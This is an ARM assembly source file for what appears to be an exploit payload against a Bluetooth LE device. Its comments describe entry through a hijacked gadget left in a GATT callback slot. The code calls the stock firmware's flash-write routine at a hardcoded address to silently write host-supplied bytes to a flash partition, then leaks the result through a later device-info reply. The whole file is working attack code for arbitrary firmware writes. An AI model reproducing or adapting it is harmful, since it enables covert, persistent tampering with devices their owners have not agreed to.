.syntax unified
.arm
.global _start

/* One silent download-partition data write (v2). Entered via gadget
 * 0x2F8A7 with r3 = value pointer. The host appends {u32 flash_addr,
 * u16 len} followed by the data bytes.
 *
 * Calls the stock partition-aware flash write wrapper
 * flash_write(addr, src, len) at 0xCCA9D and stores its return code at
 * 0x405E14 (inside the device-info reply source). No BLE traffic is
 * generated; the ATT write acknowledgement confirms the payload ran,
 * and the result is read out by the next armprobe/verify reply.
 * The GATT callback slot still holds the gadget.
 */
_start:
    push    {r4, r5, lr}
    add     r4, r3, #(hdr - _start)  /* r4 = {addr, len} header        */
    ldr     r0, [r4]                 /* flash address                  */
    ldrh    r2, [r4, #4]             /* length                         */
    add     r1, r4, #6               /* source data                    */
    ldr     r5, =0x000cca9d
    blx     r5                       /* flash_write(addr, src, len)    */
    ldr     r4, =0x00405e14
    str     r0, [r4]                 /* marker[4:8] = return code      */
    pop     {r4, r5, pc}
    .ltorg
hdr:
    /* Host appends: u32 flash address, u16 length, then the data. */
